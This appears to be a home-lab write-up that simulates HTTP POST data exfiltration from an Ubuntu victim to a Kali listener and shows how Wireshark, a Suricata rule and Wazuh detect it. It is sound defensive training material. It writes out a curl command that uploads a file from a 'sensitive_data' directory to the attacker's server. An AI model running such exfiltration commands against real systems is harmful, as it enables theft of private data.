# Attack 03 — HTTP POST Data Exfiltration

**MITRE ATT&CK:** T1048.002 (Exfiltration Over Unencrypted HTTP)
**Tools:** curl, Python `http.server`
**Direction:** Ubuntu Desktop (victim) → Kali HTTP server
**Suricata Alert:** `Possible Data Exfiltration`

---

## Objective

Simulate web-based data exfiltration — an attacker running a listener on their machine
while the victim POSTs sensitive files to it over HTTP. Unlike SCP, HTTP POST traffic
is **unencrypted** and the file content is fully visible in packet capture.

---

## Setup

### Start HTTP Server on Kali (Attacker)

```bash
python3 -m http.server 8080
```

**Output:**
```
Serving HTTP on 0.0.0.0 port 8080 (http://0.0.0.0:8080/) ...
```

Leave this terminal running. It will log all incoming requests.

---

## Commands Used

### Navigate to Sensitive Data Directory

```bash
cd ~/sensitive_data
```

> **Critical:** The `curl -F "file=@company.txt"` command requires the file to exist
> in the current directory. Running from the wrong directory causes `curl: (26) error`.

### Execute HTTP POST Exfiltration

```bash
curl -X POST -F "file=@company.txt" http://192.168.122.67:8080
```

**Output on Ubuntu (victim):**
```html
<!DOCTYPE HTML>
<html lang="en">
<head><meta charset="utf-8"><title>Error response</title></head>
<body>
<h1>Error response</h1>
<p>Error code: 501</p>
<p>Message: Unsupported method ('POST').</p>
<p>Error code explanation: 501 - Server does not support this operation.</p>
</body>
</html>
```

**Output on Kali (attacker server):**
```
192.168.122.80 - - [12/May/2026 23:31:14] code 501, message Unsupported method ('POST')
192.168.122.80 - - [12/May/2026 23:31:14] "POST / HTTP/1.1" 501 -
```

---

## Understanding the 501 Response

Python's built-in `http.server` only handles GET and HEAD requests.
It returns **HTTP 501 Not Implemented** for POST.

**This does NOT mean the attack failed for detection purposes.**

What matters:
- The HTTP POST request reached the Kali server ✅
- The request was logged on Kali ✅
- The traffic was captured in PCAP ✅
- Suricata's HTTP POST rule fired ✅
- The packet content is visible in Wireshark ✅

In a real attack, the attacker would use a proper HTTP receiver (Flask, netcat, etc.)
that accepts POST. This simulation correctly demonstrates the detection of the attempt.

---

## Wireshark Evidence

**Filter:** `http`

**Result:** 7 packets displayed out of 2514 total

**Key captured frame:**
```
Frame 2280:
  Source:      192.168.122.80 (Ubuntu victim)
  Destination: 192.168.122.67:8080 (Kali attacker)
  Protocol:    HTTP
  Info:        POST / HTTP/1.1 (text/plain)
  Length:      287 bytes
```

**Packet detail (visible in plaintext):**
```
Internet Protocol: Src 192.168.122.80, Dst 192.168.122.67
TCP: Src Port 54096, Dst Port 8080
HTTP POST / HTTP/1.1
Content-Disposition: form-da[ta]...
```

Unlike SSH, the HTTP POST content is **not encrypted**. In a real attack,
a SOC analyst using Wireshark could reconstruct the exact file being exfiltrated.

---

## Suricata Detection

**Custom rule in `/etc/suricata/rules/local.rules`:**

```
alert http any any -> any any (msg:"Possible Data Exfiltration"; flow:to_server,established; content:"POST"; http_method; sid:100001; rev:1;)
```

**Triggered alert in fast.log:**
```
Possible Data Exfiltration [**] [1:100001:1] [Classification: (null)] [Priority: 3]
{TCP} 192.168.122.80:54096 -> 192.168.122.67:8080
```

**Verify detection:**
```bash
sudo tail -f /var/log/suricata/fast.log
```

**Restart Suricata after rule changes:**
```bash
sudo systemctl restart suricata
```

---

## Full Attack Sequence

```
1. cd ~/sensitive_data              ← navigate to file location
2. python3 -m http.server 8080      ← start listener on Kali
3. curl -X POST -F "file=@company.txt" http://[KALI-IP]:8080
   ↓
4. HTTP POST packet leaves Ubuntu → captured in PCAP
5. Suricata rule fires              ← "Possible Data Exfiltration"
6. fast.log records the alert
7. eve.json forwards to Wazuh
8. Wazuh dashboard shows event
```

---

## Defensive Notes

| Control | Effect |
|---|---|
| Egress firewall blocking port 8080 | Stops connection to attacker's HTTP server |
| TLS enforcement | Makes content inspection harder (but metadata still visible) |
| DLP proxy | Inspects and blocks outbound file uploads |
| Web filtering | Block non-corporate HTTP destinations |
| SIEM alert on unusual HTTP port | Port 8080 outbound is suspicious in most environments |
| Suricata HTTP POST rule | Detects any HTTP POST to external destinations |
